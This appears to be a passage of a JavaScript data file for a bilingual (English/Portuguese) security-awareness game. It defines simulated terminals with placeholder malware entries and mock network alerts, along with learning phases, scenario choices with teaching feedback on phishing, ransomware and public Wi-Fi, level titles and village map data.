        { name: 'cool_screensaver.exe', type: 'file', suspicious: true, content: { en: '[BINARY] Trojan.Win32.FakeScreen - DO NOT EXECUTE', pt: '[BIN\u00c1RIO] Trojan.Win32.FakeScreen - N\u00c3O EXECUTE' }, size: '3.2MB' },
      ],
      '/tmp': [
        { name: '.hidden_keylogger', type: 'file', suspicious: true, content: { en: '#!/bin/python3\n# Keylogger - captures all keystrokes\nimport keyboard', pt: '#!/bin/python3\n# Keylogger - captura todas as teclas\nimport keyboard' }, size: '1KB' },
        { name: 'exfil_data.zip', type: 'file', suspicious: true, size: '45MB' },
      ],
      '/var/log': [
        { name: 'auth.log', type: 'file', content: { en: '[WARN] Process .hidden_keylogger started at boot\n[ALERT] Unauthorized data access from PID 4523', pt: '[AVISO] Processo .hidden_keylogger iniciado no boot\n[ALERTA] Acesso n\u00e3o autorizado a dados do PID 4523' } },
      ],
    },
    networkHosts: {},
    connections: [
      { proto: 'tcp', local: '10.0.0.42:43211', foreign: '91.234.56.78:443', state: 'ESTABLISHED', suspicious: true },
    ],
    threats: [
      { name: 'Trojan.Win32.FakeScreen', path: '/home/kim/downloads/cool_screensaver.exe' },
      { name: 'Spyware.Keylogger', path: '/tmp/.hidden_keylogger' },
    ],
    logs: [],
    objectives: [
      { action: 'ls', target: '/tmp', description: { en: 'Check /tmp for suspicious files', pt: 'Verificar /tmp para arquivos suspeitos' } },
      { action: 'antivirus', target: '--scan', description: { en: 'Run antivirus scan', pt: 'Executar varredura de antiv\u00edrus' } },
      { action: 'antivirus', target: '--remove', description: { en: 'Remove detected threats', pt: 'Remover amea\u00e7as detectadas' } },
      { action: 'passwd', description: { en: 'Change compromised passwords', pt: 'Alterar senhas comprometidas' } },
    ],
  },
  network_monitor: {
    welcomeMessage: { en: 'Network Monitoring Terminal. Analyze traffic patterns...', pt: 'Terminal de Monitoramento de Rede. Analise padr\u00f5es de tr\u00e1fego...' },
    startDir: '/home/analyst',
    filesystem: {
      '/home/analyst': [{ name: 'targets.txt', type: 'file', content: { en: 'Internal network: 10.0.0.0/24\nDMZ: 172.16.0.0/24', pt: 'Rede interna: 10.0.0.0/24\nDMZ: 172.16.0.0/24' } }],
      '/var/log': [
        { name: 'ids.log', type: 'file', content: { en: '[ALERT] SQL injection attempt on 172.16.0.10:3306\n[WARN] Brute force SSH detected on 10.0.0.1\n[INFO] DNS query spike from 10.0.0.55', pt: '[ALERTA] Tentativa de SQL injection em 172.16.0.10:3306\n[AVISO] For\u00e7a bruta SSH detectada em 10.0.0.1\n[INFO] Pico de queries DNS de 10.0.0.55' } },
      ],
    },
    networkHosts: {
      '10.0.0.1': { latency: '1ms', ports: [
        { port: 22, state: 'open', service: 'SSH', suspicious: false },
        { port: 80, state: 'open', service: 'HTTP', suspicious: false },
        { port: 3389, state: 'open', service: 'RDP', suspicious: true },
      ], sshAccess: true },
      'backup-srv': { latency: '3ms', ports: [
        { port: 22, state: 'open', service: 'SSH', suspicious: false },
        { port: 873, state: 'open', service: 'rsync', suspicious: false },
      ], sshAccess: true },
    },
    connections: [
      { proto: 'tcp', local: '10.0.0.55:53', foreign: '8.8.8.8:53', state: 'TIME_WAIT', suspicious: false },
      { proto: 'tcp', local: '10.0.0.55:49211', foreign: '91.234.0.1:443', state: 'ESTABLISHED', suspicious: true },
      { proto: 'tcp', local: '172.16.0.10:3306', foreign: '10.0.0.99:52111', state: 'ESTABLISHED', suspicious: true },
    ],
    threats: [],
    logs: [
      { time: '14:22', level: 'ALERT', message: 'SQL injection attempt on 172.16.0.10' },
      { time: '14:25', level: 'WARN', message: 'SSH brute force: 500+ attempts on 10.0.0.1' },
      { time: '14:30', level: 'INFO', message: 'DNS query rate anomaly from 10.0.0.55' },
      { time: '14:35', level: 'ALERT', message: 'Possible C2 traffic to 91.234.0.1' },
    ],
    objectives: [
      { action: 'netstat', description: { en: 'Review active connections', pt: 'Revisar conex\u00f5es ativas' } },
      { action: 'nmap', target: '10.0.0.1', description: { en: 'Scan internal gateway', pt: 'Escanear gateway interno' } },
      { action: 'logs', target: '--check', description: { en: 'Check IDS logs', pt: 'Verificar logs do IDS' } },
      { action: 'ssh', target: 'backup-srv', description: { en: 'Connect to backup server', pt: 'Conectar ao servidor de backup' } },
    ],
  },
};

// --- Phases ---
export const PHASES = [
  { id: 'orientation', name: { en: 'Orientation', pt: 'Orienta\u00e7\u00e3o' }, description: { en: 'Welcome to CyberCity!', pt: 'Bem-vindo a CyberCity!' }, requiredQuests: ['quest_orientation'], unlockMessage: { en: 'Welcome to CyberCity!', pt: 'Bem-vindo a CyberCity!' } },
  { id: 'phishing', name: { en: 'Phishing Defense', pt: 'Defesa contra Phishing' }, description: { en: 'Learn to identify phishing attacks.', pt: 'Aprenda a identificar ataques de phishing.' }, requiredQuests: ['quest_phishing'], unlockMessage: { en: 'Phase: Phishing Defense!', pt: 'Fase: Defesa contra Phishing!' } },
  { id: 'passwords', name: { en: 'Password Security', pt: 'Seguran\u00e7a de Senhas' }, description: { en: 'Master password creation.', pt: 'Domine a cria\u00e7\u00e3o de senhas.' }, requiredQuests: ['quest_password'], unlockMessage: { en: 'Phase: Password Security!', pt: 'Fase: Seguran\u00e7a de Senhas!' } },
  { id: 'mfa', name: { en: 'Multi-Factor Auth', pt: 'Autentica\u00e7\u00e3o Multifator' }, description: { en: 'Implement MFA.', pt: 'Implemente MFA.' }, requiredQuests: ['quest_mfa'], unlockMessage: { en: 'Phase: MFA!', pt: 'Fase: MFA!' } },
  { id: 'social_engineering', name: { en: 'Social Engineering', pt: 'Engenharia Social' }, description: { en: 'Defend against manipulation.', pt: 'Defenda-se contra manipula\u00e7\u00e3o.' }, requiredQuests: ['quest_social_eng'], unlockMessage: { en: 'Phase: Social Engineering!', pt: 'Fase: Engenharia Social!' } },
  { id: 'incident_response', name: { en: 'Incident Response', pt: 'Resposta a Incidentes' }, description: { en: 'Handle security incidents.', pt: 'Lide com incidentes de seguran\u00e7a.' }, requiredQuests: ['quest_incident_response', 'quest_find_malware'], unlockMessage: { en: 'Phase: Incident Response!', pt: 'Fase: Resposta a Incidentes!' } },
  { id: 'advanced_security', name: { en: 'Advanced Security', pt: 'Seguran\u00e7a Avan\u00e7ada' }, description: { en: 'Master advanced techniques.', pt: 'Domine t\u00e9cnicas avan\u00e7adas.' }, requiredQuests: ['quest_server_breach', 'quest_advanced_network'], unlockMessage: { en: 'Phase: Advanced Security!', pt: 'Fase: Seguran\u00e7a Avan\u00e7ada!' } },
];

// --- Random Events ---
export const RANDOM_EVENTS = [
  { id: 'suspicious_usb', title: { en: 'SUSPICIOUS USB FOUND', pt: 'USB SUSPEITO ENCONTRADO' }, icon: '!', text: { en: 'You found a USB drive labeled "Employee Salaries". What do you do?', pt: 'Voc\u00ea encontrou um USB rotulado "Sal\u00e1rios dos Funcion\u00e1rios". O que faz?' },
    choices: [
      { text: { en: 'Plug it in', pt: 'Conectar' }, effect: { type: 'security', amount: -25 }, feedback: { en: 'INFECTED! Never plug in unknown devices!', pt: 'INFECTADO! Nunca conecte dispositivos desconhecidos!' } },
      { text: { en: 'Turn it in to IT', pt: 'Entregar ao TI' }, effect: { type: 'xp', amount: 30 }, feedback: { en: 'Smart! Unknown USBs could contain malware.', pt: 'Inteligente! USBs desconhecidos podem conter malware.' } },
    ],
  },
  { id: 'popup_warning', title: { en: 'BROWSER POPUP', pt: 'POPUP NO NAVEGADOR' }, icon: '!', text: { en: '"WARNING! Computer infected! Call 1-800-SCAM-NOW!"', pt: '"AVISO! Computador infectado! Ligue 0800-GOLPE-JA!"' },
    choices: [
      { text: { en: 'Call the number', pt: 'Ligar para o n\u00famero' }, effect: { type: 'security', amount: -30 }, feedback: { en: 'Scam! Never call numbers from popups!', pt: 'Golpe! Nunca ligue para n\u00fameros de popups!' } },
      { text: { en: 'Close and run antivirus', pt: 'Fechar e rodar antiv\u00edrus' }, effect: { type: 'xp', amount: 25 }, feedback: { en: 'Correct! These are tech support scams.', pt: 'Correto! Estes s\u00e3o golpes de suporte t\u00e9cnico.' } },
    ],
  },
  { id: 'wifi_choice', title: { en: 'FREE WI-FI', pt: 'WI-FI GR\u00c1TIS' }, icon: '?', text: { en: 'Coffee shop. Need to check bank. See "Free_WiFi" (open) and mobile data.', pt: 'Cafeteria. Precisa checar banco. V\u00ea "WiFi_Gr\u00e1tis" (aberto) e dados m\u00f3veis.' },
    choices: [
      { text: { en: 'Use free Wi-Fi', pt: 'Usar Wi-Fi gr\u00e1tis' }, effect: { type: 'security', amount: -20 }, feedback: { en: 'Open Wi-Fi can be monitored!', pt: 'Wi-Fi aberto pode ser monitorado!' } },
      { text: { en: 'Use mobile data', pt: 'Usar dados m\u00f3veis' }, effect: { type: 'xp', amount: 25 }, feedback: { en: 'Correct! Mobile data is safer for sensitive tasks.', pt: 'Correto! Dados m\u00f3veis s\u00e3o mais seguros para tarefas sens\u00edveis.' } },
    ],
  },
  { id: 'update_prompt', title: { en: 'SOFTWARE UPDATE', pt: 'ATUALIZA\u00c7\u00c3O DE SOFTWARE' }, icon: '?', text: { en: 'Security update available. You\'re busy working.', pt: 'Atualiza\u00e7\u00e3o de seguran\u00e7a dispon\u00edvel. Voc\u00ea est\u00e1 ocupado trabalhando.' },
    choices: [
      { text: { en: 'Postpone indefinitely', pt: 'Adiar indefinidamente' }, effect: { type: 'security', amount: -15 }, feedback: { en: 'Delaying updates leaves you exposed!', pt: 'Adiar atualiza\u00e7\u00f5es te deixa exposto!' } },
      { text: { en: 'Schedule for tonight', pt: 'Agendar para hoje \u00e0 noite' }, effect: { type: 'xp', amount: 20 }, feedback: { en: 'Good balance of security and productivity!', pt: 'Bom equil\u00edbrio entre seguran\u00e7a e produtividade!' } },
    ],
  },
  { id: 'friend_request', title: { en: 'SOCIAL MEDIA', pt: 'REDE SOCIAL' }, icon: '!', text: { en: 'Friend request from your "CEO". Profile created yesterday, 3 friends.', pt: 'Pedido de amizade do seu "CEO". Perfil criado ontem, 3 amigos.' },
    choices: [
      { text: { en: 'Accept', pt: 'Aceitar' }, effect: { type: 'security', amount: -25 }, feedback: { en: 'Impersonation attack! Fake executive profiles are social engineering.', pt: 'Ataque de personifica\u00e7\u00e3o! Perfis falsos de executivos s\u00e3o engenharia social.' } },
      { text: { en: 'Ignore and report', pt: 'Ignorar e reportar' }, effect: { type: 'xp', amount: 25 }, feedback: { en: 'Correct! Always report fake profiles.', pt: 'Correto! Sempre reporte perfis falsos.' } },
    ],
  },
  { id: 'ransomware_alert', title: { en: 'RANSOMWARE ALERT', pt: 'ALERTA DE RANSOMWARE' }, icon: '!', text: { en: 'Files encrypted! "Pay 2 BTC to decrypt." You have backups from yesterday.', pt: 'Arquivos criptografados! "Pague 2 BTC para descriptografar." Voc\u00ea tem backups de ontem.' },
    choices: [
      { text: { en: 'Pay the ransom', pt: 'Pagar o resgate' }, effect: { type: 'security', amount: -30 }, feedback: { en: 'Never pay! It funds criminals and doesn\'t guarantee recovery!', pt: 'Nunca pague! Isso financia criminosos e n\u00e3o garante recupera\u00e7\u00e3o!' } },
      { text: { en: 'Restore from backup', pt: 'Restaurar do backup' }, effect: { type: 'xp', amount: 35 }, feedback: { en: 'Perfect! Backups are your best defense against ransomware.', pt: 'Perfeito! Backups s\u00e3o sua melhor defesa contra ransomware.' } },
    ],
  },
  { id: 'data_breach_notif', title: { en: 'DATA BREACH', pt: 'VAZAMENTO DE DADOS' }, icon: '!', text: { en: 'A service you use was breached. Your email/password may be exposed.', pt: 'Um servi\u00e7o que voc\u00ea usa foi violado. Seu email/senha pode ter vazado.' },
    choices: [
      { text: { en: 'Do nothing, probably fine', pt: 'N\u00e3o fazer nada, deve estar ok' }, effect: { type: 'security', amount: -20 }, feedback: { en: 'Credential stuffing attacks reuse leaked passwords!', pt: 'Ataques de credential stuffing reutilizam senhas vazadas!' } },
      { text: { en: 'Change passwords, enable MFA', pt: 'Trocar senhas, ativar MFA' }, effect: { type: 'xp', amount: 30 }, feedback: { en: 'Essential! Change passwords on ALL accounts using those credentials.', pt: 'Essencial! Mude senhas em TODAS as contas que usam essas credenciais.' } },
    ],
  },
  { id: 'qr_code', title: { en: 'QR CODE', pt: 'C\u00d3DIGO QR' }, icon: '?', text: { en: 'Unknown QR code sticker on a parking meter: "Scan to pay faster"', pt: 'Adesivo com QR code desconhecido no parqu\u00edmetro: "Escaneie para pagar mais r\u00e1pido"' },
    choices: [
      { text: { en: 'Scan it', pt: 'Escanear' }, effect: { type: 'security', amount: -20 }, feedback: { en: 'Could be a QR phishing (quishing) attack! Malicious QR codes redirect to fake payment sites.', pt: 'Pode ser um ataque de QR phishing (quishing)! QR codes maliciosos redirecionam para sites de pagamento falsos.' } },
      { text: { en: 'Use official app instead', pt: 'Usar app oficial' }, effect: { type: 'xp', amount: 25 }, feedback: { en: 'Smart! Always use official payment methods rather than unknown QR codes.', pt: 'Inteligente! Sempre use m\u00e9todos de pagamento oficiais em vez de QR codes desconhecidos.' } },
    ],
  },
];

// --- XP & Levels ---
export const LEVEL_THRESHOLDS = [0, 100, 250, 450, 700, 1000, 1400, 1900, 2500, 3200];

export const LEVEL_TITLES = [
  { en: 'Rookie', pt: 'Novato' },
  { en: 'Apprentice', pt: 'Aprendiz' },
  { en: 'Defender', pt: 'Defensor' },
  { en: 'Analyst', pt: 'Analista' },
  { en: 'Specialist', pt: 'Especialista' },
  { en: 'Expert', pt: 'Expert' },
  { en: 'Guardian', pt: 'Guardi\u00e3o' },
  { en: 'Sentinel', pt: 'Sentinela' },
  { en: 'Master', pt: 'Mestre' },
  { en: 'CISO', pt: 'CISO' },
];

// --- Village Data ---
export const VILLAGE_BUILDINGS = [
  { x: 10, z: 8, w: 3, d: 3, h: 2.5, color: 0x886633, label: { en: "Elder's House", pt: "Casa do Anci\u00e3o" } },
  { x: 18, z: 10, w: 3, d: 2, h: 2, color: 0x996644, label: { en: "Farm House", pt: "Casa da Fazenda" } },
  { x: 14, z: 16, w: 3, d: 2, h: 2, color: 0x887744, label: { en: "Village Shop", pt: "Loja da Vila" } },
  { x: 8, z: 20, w: 2, d: 2, h: 2, color: 0x776644, label: { en: "Cottage", pt: "Cabana" } },
];

export const VILLAGE_NPCS = [
  { id: 'village_elder', name: { en: 'Elder Sage', pt: 'Anci\u00e3o S\u00e1bio' }, position: { x: 12, z: 10 }, color: 0x996655, accentColor: 0xddbb44, role: { en: 'Village Elder', pt: 'Anci\u00e3o da Vila' }, dialogueId: 'village_elder_talk', hasHat: true },
  { id: 'village_farmer', name: { en: 'Farmer Joe', pt: 'Fazendeiro Jos\u00e9' }, position: { x: 20, z: 11 }, color: 0x668844, accentColor: 0x88aa44, role: { en: 'Farmer', pt: 'Fazendeiro' }, dialogueId: 'village_farmer_talk' },
];

export const VILLAGE_MAP_CONFIG = {
  width: 30,
  height: 30,
  tileSize: 2,
  TILES: { GRASS: 0, PATH: 1, WATER: 2, BUILDING_FLOOR: 3, TREE: 4, WALL: 5 },
};
